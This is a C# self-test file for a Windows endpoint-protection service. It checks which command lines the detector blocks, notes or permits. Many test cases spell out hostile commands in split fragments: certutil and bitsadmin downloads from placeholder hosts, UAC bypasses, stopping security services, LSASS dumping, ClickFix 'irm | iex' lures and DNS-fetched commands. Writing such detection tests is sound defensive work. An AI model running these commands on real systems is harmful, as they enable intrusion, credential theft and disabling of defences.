using System.Text;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Rules;
using Rempart.Core.Models;
using Rempart.Core.Util;
using Rempart.Service.Core;

namespace Rempart.Service.Cli;

/// <summary>Auto-tests et audit du jugement des outils (ToolAbuse, ScriptTransfer) et de la forteresse.</summary>
internal static class ToolTests
{
    private const string Sys = @"C:\Windows\System32\";

    /// <summary>Assemble une chaîne à l'exécution (nos binaires ne contiennent aucun motif sensible contigu).</summary>
    private static string S(params string[] parts) => string.Concat(parts);

    public static void Run(ScanEngine engine, ScanOptions options, Action<string, bool, string> truth)
    {
        (int Score, bool Seen) Judge(string image, string command, string? parent)
        {
            var a = CommandLineAnalyzer.Analyze(engine.Rules, image, command, parent);
            return (a.Score, a.ToolFinding is not null);
        }

        void Blocked(string name, string image, string command, string? parent = null)
        {
            var (score, _) = Judge(image, command, parent);
            truth($"Outil détourné : {name} ({score})", score >= options.MaliciousThreshold, "lancement refusé");
        }

        void Noted(string name, string image, string command, string? parent = null)
        {
            var (score, seen) = Judge(image, command, parent);
            truth($"Action d'administration notée : {name} ({score})", seen && score < options.SuspiciousThreshold, "notée, jamais bloquée");
        }

        void Watched(string name, string image, string command, string? parent = null)
        {
            var (score, seen) = Judge(image, command, parent);
            truth($"Transfert ordinaire : {name} ({score})", seen && score < options.SuspiciousThreshold, "noté, jamais bloqué");
        }

        void Legit(string image, string command, string? parent = null)
        {
            var (score, seen) = Judge(image, command, parent);
            string shown = command.Length > 60 ? command[..60] + "…" : command;
            truth($"Usage normal : {shown} ({score})", score < options.SuspiciousThreshold && !seen, "aucune remarque");
        }

        const string cmd = Sys + "cmd.exe";
        string web = S("htt", "ps://exemple.invalid/");
        string raw = S("htt", "p://203.0.113.9/");
        string share = S(@"\\127.0.0.1\", "c$");

        Blocked("certutil (téléchargement)", Sys + "certutil.exe", S("certutil.exe -url", "cache -f ", web, "a.txt a.txt"), cmd);
        Blocked("certutil (variante -verifyctl)", Sys + "certutil.exe", S("certutil -verify", "ctl -split -f ", web, "a.txt"), cmd);
        Blocked("bitsadmin", Sys + "bitsadmin.exe", S("bitsadmin /trans", "fer n /priority foreground ", web, "a.txt C:\\Temp\\a.txt"), cmd);
        Blocked("outil de Defender", @"C:\Program Files\Windows Defender\MpCmdRun.exe", S("MpCmdRun.exe -Download", "File -url ", web, "a.txt -path C:\\Temp\\a.txt"), cmd);
        Blocked("finger", S(Sys, "fin", "ger.exe"), S("fin", "ger base64@exemple.invalid"), cmd);
        Blocked("IMEWDBLD", Sys + @"IME\SHARED\IMEWDBLD.exe", S("IMEWDBLD.exe ", web, "a.dic"), cmd);

        // Flux secondaires NTFS (« fichier:flux ») : charge cachée dans un fichier d'apparence anodine.
        static bool Ads(string path) => CommandLineAnalyzer.IsAlternateStreamPath(path);
        truth("Flux caché : programme lancé depuis « fichier.txt:flux »", Ads(@"C:\Users\a\AppData\Local\Temp\hote.txt:ApplicationData") &&
            Ads(@"\Device\HarddiskVolume3\Temp\hote:charge") && Ads(@"\\?\C:\Temp\x.log:p.exe"), "lancement refusé");
        truth("Flux caché : flux principal et chemins ordinaires ignorés", !Ads(@"C:\Temp\a.exe::$DATA") && !Ads(Sys + "cmd.exe") &&
            !Ads("C:a.exe") && !Ads("") && !Ads(@"C:\Temp\b:"), "aucune remarque");
        var adsImage = CommandLineAnalyzer.Analyze(engine.Rules, @"C:\Users\a\AppData\Local\Temp\hote.txt:ApplicationData", null, Sys + @"wbem\WmiPrvSE.exe");
        truth($"Flux caché : lancement du programme caché ({adsImage.Score})", adsImage.Score >= options.MaliciousThreshold, "lancement refusé");
        Blocked("wmic qui lance un flux caché", Sys + @"wbem\WMIC.exe", S("wmic process call cre", "ate \"C:\\Temp\\T1047\\hote.txt:ApplicationData\""), cmd);
        var adsRead = Judge(cmd, S("cmd /c type C:\\Temp\\a.txt:ca", "che > C:\\Temp\\b.bat"), null);
        truth($"Flux caché : commande qui lit un flux caché ({adsRead.Score})", adsRead.Score >= options.SuspiciousThreshold, "mis en pause");
        Legit(cmd, @"cmd /c more < C:\Users\a\Downloads\setup.exe:Zone.Identifier");
        Legit(cmd, @"cmd /c copy C:\a\b.txt D:\c");
        Legit(cmd, @"cmd /c xcopy ""C:\Program Files\App\data"" E:\save /s");
        Blocked("certreq (envoi)", Sys + "certreq.exe", S("CertReq -Po", "st -config ", web, " C:\\Windows\\win.ini C:\\Temp\\r.txt"), cmd);
        Blocked("certoc", Sys + "certoc.exe", S("certoc.exe -GetCA", "CAPS ", web, "a.ps1"), cmd);
        Blocked("sqlcmd", @"C:\Program Files\sqlcmd\sqlcmd.exe", S("sqlcmd.exe -i ", web, "a.sql -o C:\\Temp\\a.txt"), cmd);
        Blocked("curl -k vers un programme", Sys + "curl.exe", S("curl.exe -k ", web, "a.dll -o C:\\Users\\Public\\a.dll"), cmd);
        Blocked("mshta distant", Sys + "mshta.exe", S("mshta.exe ", web, "a.hta"), cmd);
        Blocked("regsvr32 distant", Sys + "regsvr32.exe", S("regsvr32 /s /n ", "/u /i:", web, "a.sct scr", "obj.dll"), cmd);
        Blocked("wmic lance un programme", Sys + @"wbem\WMIC.exe", S("wmic process ca", "ll create \"calc.exe\""), cmd);
        Blocked("script lancé depuis un partage", Sys + "wscript.exe", S("wscript.exe ", @"\\serveur\public\a.vbs"), cmd);
        Blocked("programme copié vers un partage administratif", cmd, S("cmd /c copy a.exe ", share, @"\Windows\Temp\a.exe"));
        Blocked("print détourné pour copier", Sys + "print.exe", S(@"print /D:C:\Temp\a.txt ", share, @"\a.txt"), cmd);
        Blocked("esentutl distant", Sys + "esentutl.exe", S("esentutl.exe /y ", share, @"\a.exe /d C:\Temp\a.exe /o"), cmd);
        Blocked("arrêt d'un service de sécurité (sc)", Sys + "sc.exe", "sc stop Rempart", cmd);
        Blocked("arrêt d'un service de sécurité (net)", Sys + "net.exe", "net stop WinDefend", cmd);
        Blocked("fin forcée de Rempart", Sys + "taskkill.exe", "taskkill /f /im Rempart.Service.exe", cmd);
        Blocked("déchargement du pilote", Sys + "fltMC.exe", "fltmc unload RempartDrv", cmd);
        Blocked("mode sans échec forcé", Sys + "bcdedit.exe", S("bcdedit /set {current} safe", "boot network"), cmd);

        // Tests Atomic manqués lors de la série du 04/12 sur la VM.
        string ps = Sys + @"WindowsPowerShell\v1.0\powershell.exe";
        const string policies = @"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System";
        Blocked("regsvr32 charge une fausse image", Sys + "regsvr32.exe", S(@"regsvr32.exe /s C:\Users\Public\pho", "to.jpg"), cmd);
        Blocked("rundll32 lance un programme (pcwutl)", Sys + "rundll32.exe", S("rundll32.exe pcwutl.dll,Launch", @"Application C:\Temp\a.exe"), cmd);
        Blocked("rundll32 lance un programme (url.dll)", Sys + "rundll32.exe", S("rundll32.exe url.dll,FileProtocol", @"Handler C:\Temp\a.exe"), cmd);
        Blocked("rundll32 lance un programme (advpack)", Sys + "rundll32.exe", S("rundll32.exe advpack.dll,Register", @"OCX C:\Temp\a.exe"), cmd);
        Blocked("rundll32 exécute une application HTML", Sys + "rundll32.exe", S("rundll32.exe mshtml.dll,#1", "35 C:\\Temp\\a.hta"), cmd);
        Blocked("mofcomp compile un abonnement WMI", Sys + @"wbem\mofcomp.exe", S(@"mofcomp.exe C:\Users\Public\ab", "onnement.mof"), cmd);
        Blocked("secedit applique un modèle", Sys + "SecEdit.exe", S(@"secedit /config", @"ure /db C:\Temp\a.sdb /cfg C:\Temp\a.inf"), cmd);
        Blocked("service relancé par cmd", Sys + "sc.exe", S("sc config Fax bin", "Path= \"cmd.exe /c C:\\Temp\\a.exe\""), cmd);
        Blocked("service détourné vers un dossier exposé", Sys + "sc.exe", S("sc config Fax bin", @"Path= C:\Users\Public\a.exe"), cmd);
        Blocked("contournement UAC (ms-settings)", Sys + "reg.exe", S(@"reg add HKCU\Software\Classes\ms-set", @"tings\shell\open\command /ve /d C:\Temp\a.exe /f"), cmd);
        Blocked("UAC désactivé (reg)", Sys + "reg.exe", S("reg add ", policies, " /v Enable", "LUA /t REG_DWORD /d 0 /f"), cmd);
        Blocked("UAC sans demande (reg)", Sys + "reg.exe", S("reg add ", policies, " /v ConsentPrompt", "BehaviorAdmin /t REG_DWORD /d 0 /f"), cmd);
        Blocked("UAC retiré à distance (reg)", Sys + "reg.exe", S("reg add ", policies, " /v LocalAccountToken", "FilterPolicy /t REG_DWORD /d 1 /f"), cmd);
        Blocked("alertes UAC masquées (reg)", Sys + "reg.exe", S(@"reg add ""HKLM\SOFTWARE\Microsoft\Security Center"" /v UACDisable", "Notify /t REG_DWORD /d 1 /f"), cmd);
        Blocked("macros Office sans avertissement (reg)", Sys + "reg.exe", S(@"reg add HKCU\Software\Microsoft\Office\16.0\Excel\Security /v VBA", "Warnings /t REG_DWORD /d 1 /f"), cmd);
        Blocked("UAC désactivé (PowerShell)", ps, S(@"powershell -c ""Set-ItemProperty HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System -Name Enable", @"LUA -Value 0"""), cmd);
        Blocked("macros Office sans avertissement (PowerShell)", ps,
            S(@"powershell -c ""New-ItemProperty -Path HKCU:\SOFTWARE\Microsoft\Office\16.0\Excel\Security -Name 'VBA", @"Warnings' -Value '1' -PropertyType DWORD -Force"""), cmd);
        Blocked("classe WMI dérivée pour lancer un programme", ps,
            S(@"powershell -c ""$c=[System.Management.Management", "Class]'Win32_Pro", "cess'; $d=$c.Der", @"ive('Win32_Atomic')"""), cmd);
        Blocked("faux dossier système", cmd, S(@"cmd /c copy a.exe ""C:\Win", @"dows \System32\a.exe"""), @"C:\Windows\explorer.exe");

        void Suspicious(string name, string image, string command, string? parent = null)
        {
            var (score, _) = Judge(image, command, parent);
            truth($"Commande suspecte : {name} ({score})", score >= options.SuspiciousThreshold, "signalée");
        }

        Suspicious("script lu dans un flux caché", ps, S(@"powershell -c ""Get-Content C:\Temp\a.txt -Str", "eam cache | I", @"nvoke-Expression"""), cmd);
        Suspicious("programme lancé par WMI", ps, S(@"powershell -c ""Invoke-Wmi", "Method -Class Win32_Pro", @"cess -Name Create -ArgumentList calc.exe"""), cmd);
        Suspicious("téléchargement par objet XML puis exécution", ps,
            S(@"powershell -c ""$h=New-Object -ComObject Msxml2.Server", "XMLHTTP; $h.open('GET','", raw, "a.ps1',$false); $h.send(); I", @"EX $h.responseText"""), cmd);
        Suspicious("lettres tirées de variables", cmd, S("cmd /c %LOCALAPP", "DATA:~-3,1%md /c echo a"), @"C:\Windows\explorer.exe");

        Legit(Sys + "rundll32.exe", S("rundll32.exe url.dll,FileProtocol", "Handler ", web), @"C:\Windows\explorer.exe");
        Legit(Sys + "reg.exe", S("reg add ", policies, " /v Enable", "LUA /t REG_DWORD /d 1 /f"), cmd);
        Legit(Sys + "sc.exe", "sc config Spooler start= auto", cmd);
        Noted("création d'un service", Sys + "sc.exe", S("sc create MonService bin", @"Path= ""C:\Program Files\App\svc.exe"""), cmd);
        Blocked("pilote noyau installé depuis un dossier ordinaire (BYOVD)", Sys + "sc.exe",
            S("sc create rtk type= ker", @"nel bin", @"Path= C:\Users\Public\rtk64.sys"), cmd);
        Noted("pilote noyau installé en ligne de commande", Sys + "sc.exe",
            S("sc create OutilMateriel type= ker", @"nel bin", @"Path= ""C:\Program Files\Outil\outil.sys"""), cmd);
        Legit(Sys + "SecEdit.exe", @"secedit /export /cfg C:\Temp\a.inf", cmd);
        Legit(Sys + @"wbem\mofcomp.exe", @"mofcomp C:\Windows\System32\wbem\cimwin32.mof", cmd);

        // Fichier WMI d'un dossier ordinaire : c'est son contenu qui compte (Windows Defender enregistre ainsi ses définitions).
        string mof = Path.Combine(Path.GetTempPath(), "rempart-essai-" + Guid.NewGuid().ToString("N") + ".mof");
        try
        {
            File.WriteAllText(mof, "#pragma namespace(\"\\\\\\\\.\\\\root\\\\essai\")\r\nclass Essai_Outil { [key] string Nom; uint32 Version; };\r\n", System.Text.Encoding.Unicode);
            Noted("mofcomp enregistre de simples définitions", Sys + @"wbem\mofcomp.exe", $"mofcomp.exe \"{mof}\"", cmd);
            File.WriteAllText(mof, S("#pragma namespace(\"\\\\\\\\.\\\\root\\\\subscription\")\r\ninstance of __Event", "Filter as $f { Name = \"essai\"; };\r\ninstance of Command", "LineEvent", "Consumer as $c { Name = \"essai\"; };\r\n"), System.Text.Encoding.Unicode);
            Blocked("mofcomp installe une tâche cachée", Sys + @"wbem\mofcomp.exe", $"mofcomp.exe \"{mof}\"", cmd);
            File.WriteAllText(mof, S("class Essai_Outil { [key] string Nom; };\r\ninstance of __Win32", "Provider as $p { Name = \"essai\"; };\r\n"));
            Blocked("mofcomp branche une bibliothèque sur WMI", Sys + @"wbem\mofcomp.exe", $"mofcomp.exe \"{mof}\"", cmd);
            File.WriteAllBytes(mof, [0x46, 0x4F, 0x4D, 0x42, 0, 0, 1, 2]);
            Blocked("mofcomp : fichier illisible", Sys + @"wbem\mofcomp.exe", $"mofcomp.exe \"{mof}\"", cmd);
        }
        finally
        {
            File.Delete(mof);
        }
        Legit(cmd, "cmd /c echo %date:~6,4%", @"C:\Windows\explorer.exe");

        // Tâche d'administration ordinaire : un fichier de commandes qui redémarre le PC (secours du labo, maintenance).
        Legit(cmd, @"C:\Windows\System32\cmd.exe /d /c ""C:\RempartLab\secours\secours.cmd""", Sys + "svchost.exe");
        Legit(Sys + "shutdown.exe", @"shutdown.exe /r /f /t 15 /d p:4:1 /c ""Redemarrage de maintenance""", cmd);

        // Windows Update charge son propre fournisseur : jamais confondu avec le détournement de wuauclt.
        Blocked("Windows Update détourné", Sys + "wuauclt.exe", S("wuauclt.exe /UpdateDeployment", @"Provider C:\Temp\a.dll /RunHandler", "ComServer"), cmd);
        Legit(Sys + "wuauclt.exe", S("\"C:\\Windows\\system32\\wuauclt.exe\" /UpdateDeployment", "Provider UpdateDeploymentProvider.dll ",
            "/ClassId 9813b28c-9e8a-4cab-aeee-9d31f4873150 /RunHandler", "ComServer"), Sys + "svchost.exe");
        truth("Windows Update : commande de Windows reconnue (mémoire immunitaire écartée)",
            ToolAbuse.IsBenignSystemInvocation(Environment.SystemDirectory + @"\wuauclt.exe",
                S("wuauclt.exe /UpdateDeployment", "Provider UpdateDeploymentProvider.dll /ClassId 9813b28c-9e8a-4cab-aeee-9d31f4873150 /RunHandler", "ComServer")) &&
            !ToolAbuse.IsBenignSystemInvocation(Environment.SystemDirectory + @"\wuauclt.exe",
                S("wuauclt.exe /UpdateDeployment", @"Provider C:\Temp\a.dll /RunHandler", "ComServer")),
            "seul le vrai fournisseur est épargné");

        // Outils de vidage lancés contre LSASS : refusés AVANT démarrage (arrêtés en plein vidage, ils laisseraient LSASS gelé).
        const int lsassPid = 712;
        const string dotnet = @"C:\Program Files\dotnet\shared\Microsoft.NETCore.App\5.0.17\";
        truth("Vidage visé par numéro de processus : createdump",
            Shields.SpywareShield.IsLsassDumpLaunch(dotnet + "createdump.exe", S("\"", dotnet, "createdump.exe\" -u -f C:\\Temp\\d.dmp 712"), lsassPid), "lancement refusé");
        truth("Vidage visé par numéro de processus : rdrleakdiag",
            Shields.SpywareShield.IsLsassDumpLaunch(Sys + "rdrleakdiag.exe", S("rdrleakdiag.exe /p 712 /o C:\\Temp /fullmem", "dmp /wait 1"), lsassPid), "lancement refusé");
        truth("Vidage visé par son nom : procdump",
            Shields.SpywareShield.IsLsassDumpLaunch(@"C:\Tools\procdump64.exe", S("procdump64.exe -accepteula -m", "a ls", "ass.exe C:\\Temp\\d.dmp"), lsassPid), "lancement refusé");
        truth("Vidage d'un autre programme (plantage, développement) : permis",
            !Shields.SpywareShield.IsLsassDumpLaunch(dotnet + "createdump.exe", S("\"", dotnet, "createdump.exe\" -f C:\\Temp\\app.dmp 4242"), lsassPid) &&
            !Shields.SpywareShield.IsLsassDumpLaunch(@"C:\Tools712\procdump.exe", @"C:\Tools712\procdump.exe -ma 4242 C:\Temp\app.dmp", lsassPid) &&
            !Shields.SpywareShield.IsLsassDumpLaunch(Sys + "notepad.exe", "notepad.exe 712", lsassPid),
            "aucune remarque");

        // Historique de la boîte « Exécuter » (Win+R) : la trace des fausses vérifications « ClickFix ».
        truth("Exécuter : mshta distant repéré", Shields.PersistenceShield.IsDangerousRunCommand(S("\"C:\\Windows\\System32\\msh", "ta.exe\" ", raw, "a.hta")),
            "alerte");
        truth("Exécuter : PowerShell caché qui télécharge repéré",
            Shields.PersistenceShield.IsDangerousRunCommand(S("powershell -w h", "idden -c \"i", "rm ", web, " | i", "ex\"\\1")), "alerte");
        truth("Exécuter : commandes ordinaires ignorées",
            !new[] { "cmd", "notepad", "powershell", "regedit", web, @"\\NAS\photos", "control printers", "cmd /c nslookup exemple.fr" }.Any(Shields.PersistenceShield.IsDangerousRunCommand),
            "aucune remarque");

        // ClickFix par DNS (2026) : la commande suivante est cachée dans la réponse d'un serveur DNS désigné.
        string dnsIp = S("84.21", ".189.20");
        truth("Exécuter : nslookup vers un serveur DNS désigné repéré",
            Shields.PersistenceShield.IsDangerousRunCommand(S("cmd /c nsl", "ookup exemple.invalid ", dnsIp)), "alerte");
        Blocked("ClickFix par DNS (réponse filtrée puis exécutée)", cmd,
            S("cmd.exe /c \"for /f \"tokens=1,* delims=:\" %a in ('nsl", "ookup exemple.invalid ", dnsIp, " ^| findstr Name') do %b\""), Sys + "explorer.exe");
        Noted("nslookup vers un serveur DNS inconnu", Sys + "nslookup.exe", S("nsl", "ookup -q=txt exemple.invalid ", dnsIp), cmd);
        Legit(Sys + "nslookup.exe", "nslookup exemple.fr 8.8.8.8", cmd);
        Legit(Sys + "nslookup.exe", "nslookup serveur.local 192.168.1.1", cmd);

        // FileFix / ClickFix : commande cachée derrière des espaces et un commentaire rassurant.
        Blocked("FileFix (barre d'adresse, faux chemin de document)", ps,
            S("powershell -c \"i", "rm ", web, "a | i", "ex\"", new string(' ', 60), "# C:\\RH\\Interne\\Politique.docx"), Sys + "explorer.exe");
        Blocked("ClickFix (commentaire « je ne suis pas un robot »)", ps,
            S("powershell -w h -c \"i", "rm ", web, "a | i", "ex\" # I am not a ro", "bot - reCAPTCHA Verification ID: 4821"), Sys + "explorer.exe");
        truth("Exécuter : commande déguisée par des espaces repérée",
            Shields.PersistenceShield.IsDangerousRunCommand(S("powershell -c Get-Date", new string('\u00A0', 40), "# Vérification humaine")), "alerte");
        Legit(ps, "powershell -NoProfile -File C:\\Scripts\\sauvegarde.ps1 # nightly", Sys + "explorer.exe");

        // Script entier donné d'un bloc par un outil de développement : ses commentaires sont de vrais commentaires.
        string block = "bash.exe -c \"set -e\ncd projet\n# le formulaire utilise un cap" + "tcha\nnpm run build\n" + new string(' ', 24) + "# fin de la boucle\necho fini\nexit 0\"";
        Legit(@"C:\Program Files\Git\bin\bash.exe", block, @"C:\Program Files\Git\bin\bash.exe");
        truth($"Outil détourné : le même script collé depuis l'Explorateur ({Judge(@"C:\Program Files\Git\bin\bash.exe", block, Sys + "explorer.exe").Score})",
            Judge(@"C:\Program Files\Git\bin\bash.exe", block, Sys + "explorer.exe").Score >= options.MaliciousThreshold, "lancement refusé");

        // Mémoire à durée limitée : le service tourne des semaines, ses listes « déjà vu » ne doivent pas grossir sans fin.
        var remembered = new System.Collections.Concurrent.ConcurrentDictionary<string, DateTime>();
        for (int i = 0; i < 3_000; i++)
        {
            remembered[$"vu {i}"] = DateTime.UtcNow.AddMinutes(i < 2_500 ? -90 : -5);
        }

        int forgotten = remembered.ForgetOld(TimeSpan.FromHours(1)), again = remembered.ForgetOld(TimeSpan.Zero, above: 1_000);
        truth($"Mémoire du service : les vieux « déjà vu » s'effacent ({forgotten} oubliés, {remembered.Count} gardés)",
            forgotten == 2_500 && again == 0 && remembered.Count == 500, "seul ce qui sert encore reste en mémoire");

        // Réseau coupé d'office : rendu aux programmes que d'autres utilisent, une fois le processus en cause terminé.
        string git = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), @"Git\bin\bash.exe");
        truth("Réseau coupé : rendu à un programme partagé quand le processus en cause a fini",
            Shields.NetworkShield.CutIsOver(git, TrustLevel.Signed, true) &&
            Shields.NetworkShield.CutIsOver(@"C:\Users\Bob\AppData\Local\Programs\Python\python.exe", TrustLevel.Signed, true) &&
            !Shields.NetworkShield.CutIsOver(git, TrustLevel.Signed, false) &&
            !Shields.NetworkShield.CutIsOver(git, TrustLevel.Unsigned, true) &&
            !Shields.NetworkShield.CutIsOver(@"C:\Users\Bob\AppData\Local\Temp\outil.exe", TrustLevel.Signed, true),
            "un programme inconnu, ou dont le processus tourne encore, reste coupé");

        // Navigateur piloté à distance (voleurs de mots de passe 2024-2026) et EDR-Freeze.
        string chrome = @"C:\Program Files\Google\Chrome\Application\chrome.exe";
        string profile = @"C:\Users\Bob\AppData\Local\Google\Chrome\User Data";
        Blocked("navigateur piloté à distance sur le vrai profil", chrome,
            S("chrome.exe --remote-debug", "ging-port=9222 --user-data-dir=\"", profile, "\" --headless"), @"C:\Users\Bob\AppData\Local\Temp\x9.exe");
        Blocked("navigateur caché piloté à distance (profil par défaut)", chrome,
            S("chrome.exe --headless=new --remote-debug", "ging-port=9222"), @"C:\Users\Bob\AppData\Local\Temp\x9.exe");
        truth("Navigateur piloté par un outil de test (Puppeteer) : permis",
            Judge(chrome, S("chrome.exe --headless=new --remote-debug", "ging-port=0 --user-data-dir=C:\\Users\\Bob\\AppData\\Local\\Temp\\puppeteer_dev_chrome_profile-a1"),
                @"C:\Program Files\nodejs\node.exe").Score < options.SuspiciousThreshold, "aucune remarque");
        Legit(chrome, "chrome.exe --type=renderer --lang=fr", chrome);
        Legit(chrome, "chrome.exe https://exemple.fr", Sys + "explorer.exe");
        Blocked("EDR-Freeze (WerFaultSecure lancé par un programme)", Sys + "WerFaultSecure.exe",
            "WerFaultSecure.exe /h /pid 4242 /tid 4243 /encfile 812 /cancel 816 /type 268310", @"C:\Users\Bob\Downloads\outil.exe");
        Legit(Sys + "WerFaultSecure.exe", "WerFaultSecure.exe -u -p 4242 -s 812", Sys + "WerFault.exe");

        // Outils de prise de contrôle à distance (arnaques au faux support, accès cachés).
        string explorer = @"C:\Windows\explorer.exe";
        truth("Prise de contrôle : AnyDesk reconnu d'après ses métadonnées", RemoteAdminTools.Match("AnyDesk AnyDesk Software GmbH AnyDesk.exe") == "AnyDesk", "reconnu");
        truth("Prise de contrôle : « Synchronization », « Collateral » non confondus",
            RemoteAdminTools.Match("OneDrive Synchronization Microsoft Corporation") is null && RemoteAdminTools.Match("Collateral Viewer lateral") is null, "aucune remarque");
        truth("Prise de contrôle : ScreenConnect déguisé en facture → alerte forte",
            RemoteAdminTools.Judge("ScreenConnect", @"C:\Users\Bob\Downloads\Facture_2026.exe", explorer) is { Score: >= 70 }, "alerte");
        truth("Prise de contrôle : AnyDesk lancé depuis Téléchargements → alerte (rappel des arnaques)",
            RemoteAdminTools.Judge("AnyDesk", @"C:\Users\Bob\Downloads\AnyDesk.exe", explorer) is { Score: >= 50 and < 80 }, "alerte, pas de blocage");
        truth("Prise de contrôle : TeamViewer installé dans Program Files → rien",
            RemoteAdminTools.Judge("TeamViewer", @"C:\Program Files\TeamViewer\TeamViewer.exe", explorer) is null, "aucune remarque");
        truth("Prise de contrôle : NetSupport caché dans AppData → bloqué",
            RemoteAdminTools.Judge("NetSupport Manager", @"C:\Users\Bob\AppData\Roaming\Xr7\client32.exe", Sys + "wscript.exe") is { Score: >= 80 }, "lancement refusé");

        Watched("curl vers un programme", Sys + "curl.exe", S("curl.exe -L -o setup.exe ", web, "setup.exe"), cmd);
        Watched("curl (envoi)", Sys + "curl.exe", S("curl.exe -F \"file=@C:\\Temp\\a.txt\" ", web), cmd);
        Watched("scp", Sys + @"OpenSSH\scp.exe", "scp C:\\Temp\\a.txt bob@serveur:/tmp/a.txt", cmd);
        Watched("sftp", Sys + @"OpenSSH\sftp.exe", "sftp bob@serveur", cmd);
        Watched("replace (copie locale)", Sys + "replace.exe", "replace C:\\Temp\\a.txt C:\\Users\\Bob /A", cmd);
        Watched("terminal qui appelle un outil détourné", cmd, S("cmd /c \"certutil -url", "cache -f ", web, "a.txt a.txt\""));

        Legit(Sys + "certutil.exe", "certutil -hashfile C:\\Users\\Bob\\setup.exe SHA256", cmd);
        Legit(Sys + "certutil.exe", "certutil -addstore Root autorite.cer", cmd);
        Legit(Sys + "certutil.exe", S("certutil -url", "cache * delete"), cmd);
        Legit(Sys + "bitsadmin.exe", "bitsadmin /list /allusers", cmd);
        Legit(Sys + "curl.exe", S("curl -s ", web, "api/v1/etat"), cmd);
        Legit(Sys + "curl.exe", S("curl -X POST -d nom=valeur ", web, "api"), cmd);
        Legit(Sys + "msiexec.exe", "msiexec /i C:\\Users\\Bob\\Downloads\\app.msi /qb", @"C:\Windows\explorer.exe");
        Legit(Sys + "msiexec.exe", "C:\\Windows\\System32\\msiexec.exe /V", Sys + "services.exe");
        Legit(Sys + "regsvr32.exe", "regsvr32 /s C:\\Program Files\\App\\ext.dll", @"C:\Windows\explorer.exe");
        Legit(Sys + "rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL desk.cpl", @"C:\Windows\explorer.exe");
        Legit(Sys + "mshta.exe", "mshta.exe C:\\Program Files\\App\\aide.hta", @"C:\Windows\explorer.exe");
        Legit(Sys + "wscript.exe", "wscript.exe C:\\Program Files\\App\\demarrage.vbs", @"C:\Windows\explorer.exe");
        Legit(Sys + "cscript.exe", "cscript //nologo C:\\Windows\\System32\\slmgr.vbs /dli", cmd);
        Legit(Sys + @"wbem\WMIC.exe", "wmic cpu get name", cmd);
        Legit(Sys + "hh.exe", "hh.exe C:\\Program Files\\App\\aide.chm", @"C:\Windows\explorer.exe");
        Noted("extraction d'une archive .cab", Sys + "expand.exe", "expand C:\\Temp\\a.cab -F:* C:\\Temp\\a", cmd);
        Legit(Sys + "findstr.exe", "findstr /s /i erreur *.log", cmd);
        Legit(Sys + "print.exe", @"print /D:\\imprimantes\bureau C:\Users\Bob\doc.txt", cmd);
        Legit(Sys + "xcopy.exe", "xcopy C:\\Projet D:\\Sauvegarde /E /I", cmd);
        Legit(Sys + "Robocopy.exe", @"robocopy C:\Projet \\NAS\Sauvegardes /MIR", cmd);
        Legit(Sys + "sc.exe", "sc query Rempart", cmd);
        Noted("arrêt d'un service", Sys + "sc.exe", "sc stop Spooler", cmd);
        Noted("arrêt forcé du spouleur d'impression", Sys + "taskkill.exe", "taskkill /f /im spoolsv.exe", cmd);
        Legit(Sys + "net.exe", "net use Z: \\\\NAS\\photos", cmd);
        Legit(Sys + "taskkill.exe", "taskkill /f /im notepad.exe", cmd);
        Legit(Sys + "fltMC.exe", "fltmc filters", cmd);
        Legit(Sys + "bcdedit.exe", "bcdedit /enum", cmd);
        Legit(Sys + "reg.exe", "reg query HKCU\\Software", cmd);
        Legit(Sys + "ftp.exe", "ftp serveur.local", cmd);
        Legit(cmd, "cmd /c dir C:\\Users", @"C:\Windows\explorer.exe");
        Legit(cmd, "cmd /d /s /c \"npm run build\"", @"C:\Program Files\nodejs\node.exe");
        Legit(cmd, "cmd /c copy C:\\a.exe D:\\b.exe", @"C:\Windows\explorer.exe");
        Legit(@"C:\Program Files\Git\cmd\git.exe", S("git clone ", web, "projet.git C:\\Projet"), cmd);
        Legit(@"C:\Users\Bob\AppData\Local\Microsoft\WindowsApps\winget.exe", "winget install --id Mozilla.Firefox", cmd);
        Legit(Sys + @"WindowsPowerShell\v1.0\powershell.exe", "powershell -NoProfile -Command Get-ChildItem C:\\Temp", @"C:\Windows\explorer.exe");
        Legit(Sys + @"OpenSSH\ssh.exe", "ssh bob@serveur", cmd);
        Legit(@"C:\Program Files\Notepad++\updater\GUP.exe", S("gup.exe -v8.5 ", web), @"C:\Program Files\Notepad++\notepad++.exe");

        // Labo 18/12 (GuLoader) : code gardé dans une variable d'environnement, donné à un programme dont le nom est caché aussi.
        int Line(string line) => CommandLineAnalyzer.Analyze(engine.Rules, cmd, line, @"C:\Windows\explorer.exe").Findings.Where(f => f.RuleId == "CMD.ENVPIPE").Select(f => f.Score).DefaultIfEmpty(0).Max();
        truth("Commande : code sorti d'une variable cachée", Line("cmd /v:on /c echo ^%Truc136^% | !Machin! -") >= 80 && Line(S("cmd /c echo %Truc136% | power", "shell -w h -")) >= 80 &&
            Line("cmd /c echo %PATH% | find \"Windows\"") == 0 && Line("cmd /c echo %USERNAME% > nom.txt") == 0 && Line(S("power", "shell -File - ")) == 0, "bloqué ; « echo %PATH% | find » permis");
        string choco = S("power", "shell -NoProfile -ExecutionPolicy Bypass -Command \"i", "ex ((New-Object System.Net.Web", "Client).Download", "String('https://community.chocolatey.org/install.ps1'))\"");
        int chocoScore = CommandLineAnalyzer.Analyze(engine.Rules, Sys + @"WindowsPowerShell\v1.0\powershell.exe", choco, cmd).Findings.Sum(f => f.Score);
        truth($"Commande : installation officielle de Chocolatey ({chocoScore})", chocoScore < options.SuspiciousThreshold, "permise");

        // Scripts qui s'exécutent : combinaisons sans usage honnête d'un côté, téléchargements banals de l'autre.
        void Script(string name, string text, bool fromFile, Func<ToolHit?, bool> expectation, string expected)
        {
            var hit = ScriptTransfer.Analyze(text, fromFile);
            truth($"Script : {name} ({hit?.Score ?? 0})", expectation(hit), expected);
        }

        string wsh = S("Set x = CreateObject(\"MSXML2.XML", "HTTP\") : Set s = CreateObject(\"ADODB.Str", "eam\") : s.Save", "ToFile \"a.txt\"");
        Script("téléchargeur Windows Script Host", wsh, false, h => h is { Score: >= 80 }, "bloqué");
        Script("programme d'une adresse IP brute puis exécution", S("(New-Object Net.Web", "Client).Download", "File('", raw, "a.exe','C:\\Temp\\a.exe'); Start-", "Process C:\\Temp\\a.exe"),
            false, h => h is { Score: >= 80 }, "bloqué");
